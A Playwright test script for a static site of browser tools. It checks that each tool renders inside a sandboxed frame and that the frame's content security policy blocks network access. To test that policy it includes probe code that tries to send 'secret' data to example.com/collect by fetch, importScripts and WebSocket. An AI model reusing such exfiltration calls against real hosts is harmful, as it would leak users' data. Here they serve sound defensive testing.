// Loads every tool page from the built site and checks, in a real browser, that:
//  - the tool renders inside its sandboxed frame without script errors,
//  - the frame makes no requests beyond its own static files,
//  - a fetch attempted inside the frame is refused by its CSP,
//  - a frame may start a worker only if its tool needs one, and that worker cannot reach the
//    network either (it inherits the frame's CSP),
//  - the AI background remover runs its model without freezing the frame.
// Run after `npm run build`. Usage: node tests/sandbox.test.mjs
// In another engine: SIT_BROWSER=firefox (or webkit, Safari's engine) node tests/sandbox.test.mjs;
// `npm run test:browsers` runs all three.
import { chromium, firefox, webkit } from 'playwright';
import { spawn } from 'node:child_process';
import { setTimeout as sleep } from 'node:timers/promises';
import { mkdirSync } from 'node:fs';

const ENGINE = process.env.SIT_BROWSER || 'chromium';
const engines = { chromium, firefox, webkit };
if (!engines[ENGINE]) { console.error(`SIT_BROWSER must be one of: ${Object.keys(engines).join(', ')}`); process.exit(2); }
// A port per engine, so the three can run side by side.
const PORT = { chromium: 4329, firefox: 4330, webkit: 4331 }[ENGINE];
const BASE = `http://localhost:${PORT}`;
const tools = {
  'json-formatter': 'trailing comma',
  'xml-formatter': 'Well-formed XML',
  'text-compare': 'removed',
  'hash-generator': 'b94d27b9934d3e08a52e52d7da7dabfac484efe37a5380ee9088f7ace2efcde9',
  'jwt-decoder': 'Within its valid time',
  'base64': 'UTF-8 text',
  'uuid-generator': '2022-02-22T19:22:22.000Z',
  'unix-timestamp': '2023-11-14T22:13:20Z',
  'json-compare': 'type changed',
  'yaml-json': 'Converted to JSON',
  'csv-json': '4 rows × 5 columns',
  'bic-validator': 'Well-formed BIC',
  'canadian-routing-number': 'Well-formed Canadian routing number',
  'aba-routing-number': 'Valid ABA routing number',
  'rf-creditor-reference': 'Valid RF reference',
  'sepa-creditor-identifier': 'Valid creditor identifier',
  'ach-file-viewer': 'Every count and total matches',
  'mt940-to-csv': 'every balance adds up',
  'mt103-viewer': 'MT103 reads cleanly',
  'fancy-text-generator': '𝐅𝐚𝐧𝐜𝐲 𝐭𝐞𝐱𝐭',
  'pdf-metadata': 'Sam Example',
  'wifi-qr-code': 'WIFI:T:WPA;S:Cafe-Guest;',
  'invoice-generator': 'Total due (CAD)',
  'mp3-cutter': 'Keeping 0:04.0 of 0:04.0',
  // The sample clip is recorded from a canvas; WebKit builds without a video encoder (Linux CI)
  // cannot record, and the tool then asks for a video instead. Either way it must load cleanly.
  'video-to-gif': ENGINE === 'webkit' ? /× 270 px|Open a video to start/ : ' × 270 px',
  'passport-photo': 'Top of the head (not the hair above it) on the upper line',
  'mt103-to-pacs008': 'things to review before sending',
  'cpa-005-file-viewer': 'Every total matches',
  'pain-001-validator': 'No problems found',
  'camt-053-to-csv': 'Opening balance + booked entries = closing balance',
  'pain-002-viewer': 'partly accepted',
  'regex-tester': '3 matches, 3 groups each',
  'url-encoder': '2 tracking parameters',
  'password-generator': 'Very strong',
  'cron-expression': 'At 09:00, on Monday through Friday',
  'iban-validator': 'Valid IBAN format',
  'luhn-check': 'Passes the Luhn check',
  'iso20022-viewer': 'Header total equals sum of transactions',
  'ca-address-iso20022': '<BldgNb>123</BldgNb>',
  'qr-code-generator': 'Version 2 · 25 × 25 modules',
  'merge-pdf': '2 files → one PDF of 5 pages.',
  'split-pdf': 'New PDF, in this order: A1-2, B1, A5.',
  'images-to-pdf': 'Make PDF of 2 pages',
  'compress-image': 'smaller.',
  'resize-image': 'Download 1600 × 1000',
  'convert-image': '→ JPEG',
  'word-counter': 'Fairly easy',
  'compress-pdf': 'pictures recompressed',
  'pdf-to-jpg': '2 pages converted to JPG',
  'pdf-to-png': '2 pages converted to PNG',
  'jpg-to-pdf': 'Make PDF of 2 pages',
  'png-to-pdf': 'Make PDF of 2 pages',
  'webp-to-png': '→ PNG',
  'webp-to-jpg': '→ JPEG',
  'png-to-jpg': '→ JPEG',
  'jpg-to-png': '→ PNG',
  'avif-to-jpg': '→ JPEG',
  'png-to-webp': '→ WebP',
  'png-to-ico': '→ ICO',
  'sign-pdf': 'Download signed PDF (1 mark)',
  'organize-pdf': 'No changes yet',
  'rotate-pdf': 'No changes yet',
  'delete-pdf-pages': 'No changes yet',
  'remove-exif': 'location (43.6532° N, 79.3832° W)',
  'color-converter': 'rgb(194 24 91)',
  'hex-to-rgb': 'rgb(31 58 138)',
  'rgb-to-hex': '#1f3a8a',
  'contrast-checker': '4.47 : 1',
  'remove-background': 'Press “Remove background with AI”',
  'transparent-signature': 'Keep faint strokes',
  'remove-white-background': '% of the picture is now transparent',
  'add-page-numbers': 'pages numbered',
  'watermark-pdf': 'Watermark added',
  'protect-pdf': 'What people can do',
  'unlock-pdf': 'password is',
  'qr-scanner': 'QR code found',
  'barcode-generator': 'Check digit 1 added',
  'compress-image-to-20kb': 'Under 20 KB: ',
  'compress-image-to-50kb': 'Under 50 KB: ',
  'compress-image-to-100kb': 'Under 100 KB: ',
  'compress-pdf-to-1mb': 'Under 1 MB: ',
  'compress-pdf-to-500kb': 'Under 500 KB: ',
  'compress-pdf-to-200kb': 'Under 200 KB: ',
  'compress-pdf-to-100kb': 'Under 100 KB: ',
  'compress-pdf-to-50kb': 'Under 50 KB: ',
  'compress-pdf-to-2mb': 'Under 2 MB: ',
  'compress-pdf-to-4mb': 'Under 4 MB: ',
  'compress-pdf-to-5mb': 'Under 5 MB: ',
  'sql-formatter': 'Formatted · 1 statement · ',
  'excel-to-csv': '4 rows × 5 columns',
  'csv-to-excel': 'One sheet, “data”: 4 rows × 6 columns.',
  'compare-csv': 'Rows matched by id.',
  'merge-csv': '2 files → 4 rows, 5 columns',
  'remove-duplicate-rows': '1 group of copies',
  'svg-to-png': '1 SVG converted to PNG',
  'svg-to-jpg': '1 SVG converted to JPEG',
  'crop-image': 'Crop 1000 × 1000',
  'rotate-image': 'Rotated 1 picture',
  'flip-image': 'Flipped 1 picture',
  'add-text-to-image': 'Text added to 1 picture',
  'watermark-image': 'Watermark added to 1 picture',
  'merge-images': 'Merged picture of 4 pictures',
  'photo-collage': 'Collage of 4 pictures',
  'blur-image': '1 area blurred',
  'pixelate-image': '1 area pixelated',
  'blur-face': '1 area blurred',
  'income-tax-calculator': 'Ontario, 2026: $47,339.75 a year after tax',
  'ontario-income-tax-calculator': 'Estimated take-home pay for 2026 in Ontario',
  'take-home-pay-calculator': 'Ontario, 2026: $39,285.39 a year after tax',
  'sales-tax-calculator': '$100.00 plus HST (13%) is $113.00',
  'hst-calculator': '$100.00 plus HST (13%) is $113.00',
  'compound-interest-calculator': '$50,969.84 after 10 years',
  'tfsa-calculator': '$109,000 of TFSA room in 2026',
  'rrsp-calculator': 'About $1,482.50 less tax for 2026',
  'bmi-calculator': 'BMI 22.9: Normal weight',
  'tip-calculator': 'Each person pays $33.04',
  'discount-calculator': '$80.00 with 25% then 10% off is $54.00',
  'case-converter': 'Converted to Title Case',
  'sort-lines': 'Sorted 10 lines',
  'alphabetize-list': 'Sorted 10 lines',
  'remove-duplicate-lines': 'Removed 4 duplicate lines: 10 lines down to 5',
  'find-and-replace': 'Replaced 6 matches',
  'lorem-ipsum-generator': 'Generated 3 paragraphs',
  'random-number-generator': 'Each number from 1 to 100 is equally likely',
  'spin-the-wheel': '8 entries on the wheel',
  'random-name-picker': '8 names on the wheel',
  'dice-roller': '2 dice with 6 sides',
  'flip-a-coin': 'Heads and tails are equally likely',
  'online-timer': 'Timer set for 05:00',
  'stopwatch': 'Stopwatch ready',
  'countdown-timer': 'Counting down to the date',
  'typing-test': 'Start typing to begin',
  'pdf-to-word': 'Converted 2 pages to Word: 6 headings',
  'crop-pdf': 'Ready to crop',
  'grayscale-pdf': 'Checked: no colour left on any of the 2 pages',
  'resize-pdf': '2 pages resized to A4',
  'html-formatter': 'Checked against your HTML',
  'html-minifier': '% smaller',
  'css-minifier': '% smaller',
  'css-formatter': 'Checked against your CSS',
  'javascript-formatter': 'Checked against your JavaScript',
  'javascript-minifier': '% smaller',
  'markdown-editor': 'min read',
  'markdown-to-html': 'Converted to HTML',
  'pdf-workspace': 'Your PDF: 5 pages from 2 files.',
  'ocr-pdf': 'Your PDF: 1 page · scanned pages made searchable.',
  'create-fillable-pdf': 'Create a fillable form: Choose Text field',
  'number-base-converter': 'Read as decimal. 3 decimal digits · 8 bits · 1 byte.',
  'binary-to-decimal': 'Read as binary. 3 decimal digits · 8 bits · 1 byte.',
  'text-to-binary': '7 characters → 10 bytes in UTF-8.',
  'image-color-picker': 'sample-photo.jpg · 1200 × 760',
  'image-to-text': 'Read 70 words',
  'edit-pdf': 'Download edited PDF (2 changes)',
  'fill-pdf-form': '4 of 8 fields filled',
  'redact-pdf': 'Marked 2 matches',
  'pdf-to-text': 'Text from 2 pages extracted',
  'extract-images-from-pdf': '2 pictures found',
  'percentage-calculator': '15% of 80 is 12',
  'percentage-change-calculator': 'an increase of 25%',
  'age-calculator': 'Born on a Tuesday',
  'date-difference-calculator': 'Weekdays (Monday to Friday)',
  'unit-converter': '1 Kilometre (km) = 0.6213711922 Mile (mi)',
  'kg-to-lbs': '1 Kilogram (kg) = 2.204622622 Pound (lb)',
  'time-zone-converter': 'Times shown for',
  'mortgage-calculator': 'Mortgage payment worked out: $2,908.02',
  'loan-calculator': 'Loan payment worked out: $594.04',
};

// Tools whose frame runs an engine in a background worker (worker: true in the tool's src/data/catalog file).
const workerTools = new Set(['remove-background', 'image-to-text', 'blur-image', 'pixelate-image', 'blur-face', 'passport-photo', 'us-passport-photo', 'canada-passport-photo', 'uk-passport-photo', 'schengen-visa-photo', 'passport-size-photo', 'india-passport-photo', 'pdf-workspace', 'ocr-pdf', 'create-fillable-pdf', 'compress-pdf', 'compress-pdf-to-50kb', 'compress-pdf-to-100kb', 'compress-pdf-to-200kb', 'compress-pdf-to-500kb', 'compress-pdf-to-1mb', 'compress-pdf-to-2mb', 'compress-pdf-to-4mb', 'compress-pdf-to-5mb']); // the PDF ones read scans (OCR) or compress in the background

// Run inside a tool frame: start a blob: worker that tries to send data out three ways.
const probeWorker = async () => {
  const src = `onmessage = async () => {
    const r = {};
    try { await fetch('https://example.com/collect', { method: 'POST', body: 'secret' }); r.fetch = 'sent'; } catch { r.fetch = 'blocked'; }
    try { importScripts('https://example.com/collect.js'); r.importScripts = 'loaded'; } catch { r.importScripts = 'blocked'; }
    try {
      const ws = new WebSocket('wss://example.com/collect');
      r.websocket = await new Promise((res) => { ws.onopen = () => res('open'); ws.onerror = () => res('blocked'); setTimeout(() => res('blocked'), 3000); });
    } catch { r.websocket = 'blocked'; }
    postMessage(r);
  };`;
  try {
    const w = new Worker(URL.createObjectURL(new Blob([src], { type: 'text/javascript' })));
    return await new Promise((res) => {
      w.onmessage = (e) => res(e.data);
      w.onerror = () => res('no worker');
      w.postMessage(0);
      setTimeout(() => res('no worker'), 6000);
    });
  } catch { return 'no worker'; }
};

const server = spawn('npx', ['astro', 'preview', '--ignore-lock', '--port', String(PORT)], { stdio: 'ignore' });
let failed = 0;
try {
  for (let i = 0; i < 50; i++) { try { await fetch(BASE); break; } catch { await sleep(200); } }
  const browser = await engines[ENGINE].launch();
  mkdirSync(`test-results/${ENGINE}`, { recursive: true });
  for (const [slug, expected] of Object.entries(tools)) {
    const page = await browser.newPage({ viewport: { width: 1280, height: 900 } });
    const errors = [];
    const sandboxRequests = [];
    page.on('pageerror', (e) => errors.push(e.message));
    page.on('console', (m) => { if (m.type() === 'error') errors.push(m.text()); });
    page.on('request', (r) => {
      const f = r.frame();
      // blob: URLs are in-memory objects made by the page itself (image previews), not network requests.
      if (f && f.url().includes('/sandbox/') && !r.url().startsWith('blob:')) sandboxRequests.push(new URL(r.url()).pathname);
    });
    await page.goto(`${BASE}/${slug}/`);
    const frame = page.frameLocator('iframe[data-tool-frame]');
    let ok = true;
    try {
      // QR tools fold the encoded text and version under "Style and options": open it, as a person would.
      if (slug.includes('qr-code')) await frame.locator('.qropts > summary').click({ timeout: 8000 });
      await frame.locator('#app').getByText(expected, { exact: false }).first().waitFor({ timeout: 8000 });
    } catch { ok = false; errors.push(`expected text not found: ${expected}`); }

    // Try to send data out from inside the sandbox; the CSP must refuse it.
    const handle = page.frames().find((f) => f.url().includes(`/sandbox/${slug}/`));
    const leak = await handle.evaluate(async () => {
      try { await fetch('https://example.com/collect', { method: 'POST', body: 'secret' }); return 'sent'; }
      catch { return 'blocked'; }
    });
    // A worker: refused outright unless the tool needs one; if allowed, still offline.
    const worker = await handle.evaluate(probeWorker);
    if (workerTools.has(slug)) {
      if (worker === 'no worker') { ok = false; errors.push('this tool needs a worker, but the frame refused one'); }
      else if (Object.values(worker).some((v) => v !== 'blocked')) { ok = false; errors.push('worker reached the network: ' + JSON.stringify(worker)); }
    } else if (worker !== 'no worker') { ok = false; errors.push('frame started a worker it does not need: ' + JSON.stringify(worker)); }

    // OCR reads in its background worker: picking a second language reads the sample again, and
    // the frame must keep drawing meanwhile.
    if (slug === 'image-to-text') {
      await handle.evaluate(() => {
        self.__gap = 0; self.__busy = false; let last = performance.now();
        const loop = (t) => { self.__gap = Math.max(self.__gap, t - last); last = t; if (!self.__stop) requestAnimationFrame(loop); };
        requestAnimationFrame(loop);
        new MutationObserver(() => { if (/Loading|Reading/.test(document.getElementById('app').innerText)) self.__busy = true; }).observe(document.getElementById('app'), { subtree: true, childList: true, characterData: true });
      });
      await frame.locator('#lang2').selectOption('fra');
      try {
        await handle.waitForFunction(() => self.__busy && /Read \d+ words/.test(document.getElementById('app').innerText), null, { timeout: 90000 });
        const gap = await handle.evaluate(() => { self.__stop = true; return Math.round(self.__gap); });
        if (gap > 1000) { ok = false; errors.push(`the frame froze for ${gap} ms while reading text`); }
        // The sample is small enough to read quickly even on the frame's own thread, so also
        // require the worker: large scans take seconds a page.
        const where = await handle.evaluate(() => document.getElementById('app').dataset.engine);
        if (where !== 'worker') { ok = false; errors.push(`text was read on the frame's own thread (${where}), not in the background worker`); }
      } catch { ok = false; errors.push('reading the sample again did not finish'); }
    }

    // Compress PDF works in the background worker: choosing another level compresses the sample
    // again, and the frame must keep drawing meanwhile. The sample is small enough to compress
    // quickly on the frame's own thread too, so that thread's engine is made to refuse: the
    // result can then only have come from the worker.
    if (slug === 'compress-pdf') {
      try {
        await frame.locator('#app[data-engine]').waitFor({ state: 'attached', timeout: 30000 });
        await frame.getByText('pictures recompressed').first().waitFor({ timeout: 60000 });
        await handle.evaluate(async () => { (await SIT.ready).compress = () => { throw new Error('compressed on the frame thread'); }; });
        await handle.evaluate(() => {
          self.__gap = 0; self.__busy = false; let last = performance.now();
          const loop = (t) => { self.__gap = Math.max(self.__gap, t - last); last = t; if (!self.__stop) requestAnimationFrame(loop); };
          requestAnimationFrame(loop);
          new MutationObserver(() => { if (/Compressing/.test(document.getElementById('app').innerText)) self.__busy = true; }).observe(document.getElementById('app'), { subtree: true, childList: true, characterData: true });
        });
        await frame.getByRole('button', { name: 'Smallest file' }).click();
        await handle.waitForFunction(() => self.__busy && /pictures recompressed/.test(document.getElementById('app').innerText), null, { timeout: 60000 });
        const gap = await handle.evaluate(() => { self.__stop = true; return Math.round(self.__gap); });
        if (gap > 1000) { ok = false; errors.push(`the frame froze for ${gap} ms while compressing`); }
        const where = await handle.evaluate(() => document.getElementById('app').dataset.engine);
        if (where !== 'worker') { ok = false; errors.push(`the PDF was compressed on the frame's own thread (${where}), not in the background worker`); }
      } catch (e) { ok = false; errors.push('compressing the sample again did not finish: ' + String(e).slice(0, 120)); }
    }

    // The AI model must run without freezing the frame (a frozen frame shows as a grey block).
    if (slug === 'remove-background') {
      await handle.evaluate(() => {
        self.__gap = 0; let last = performance.now();
        const loop = (t) => { self.__gap = Math.max(self.__gap, t - last); last = t; if (!self.__stop) requestAnimationFrame(loop); };
        requestAnimationFrame(loop);
      });
      await frame.getByRole('button', { name: 'Remove background with AI' }).click();
      try {
        await frame.locator('#app').getByText('in this tab. Check the edges', { exact: false }).waitFor({ timeout: 90000 });
        const gap = await handle.evaluate(() => { self.__stop = true; return Math.round(self.__gap); });
        if (gap > 1000) { ok = false; errors.push(`the frame froze for ${gap} ms while the AI ran`); }
      } catch { ok = false; errors.push('AI background removal did not finish'); }
    }

    // Only the attempts above should be refused; any other CSP report (an inline style, a
    // script) means part of the tool silently does not work.
    const cspErrors = errors.filter((e) => e.includes('example.com/collect') || (!workerTools.has(slug) && /worker/i.test(e) && /Content.Security.Policy/i.test(e)));
    // WebKit reports this as an error now and then while the test resizes the page for its
    // full-page screenshot. It is a notice (the observer's notes arrive a frame later), not a
    // fault: loaded on its own, each frame reports its height once and never loops.
    const notices = errors.filter((e) => /ResizeObserver loop completed with undelivered notifications/.test(e));
    const realErrors = errors.filter((e) => !cspErrors.includes(e) && !notices.includes(e));
    const unexpected = sandboxRequests.filter((p) => !p.startsWith('/sandbox/'));
    if (leak !== 'blocked') { ok = false; realErrors.push('fetch from sandbox was not blocked'); }
    if (unexpected.length) { ok = false; realErrors.push('unexpected requests: ' + unexpected.join(', ')); }
    if (realErrors.length) ok = false;
    await page.screenshot({ path: `test-results/${ENGINE}/${slug}.png`, fullPage: true });
    console.log(`${ok ? 'PASS' : 'FAIL'} [${ENGINE}] ${slug}${realErrors.length ? '\n   ' + realErrors.join('\n   ') : ''}`);
    if (!ok) failed++;
    await page.close();
  }
  await browser.close();
} finally {
  server.kill();
}
console.log(failed ? `[${ENGINE}] ${failed} failed` : `[${ENGINE}] all passed`);
process.exit(failed ? 1 : 0);
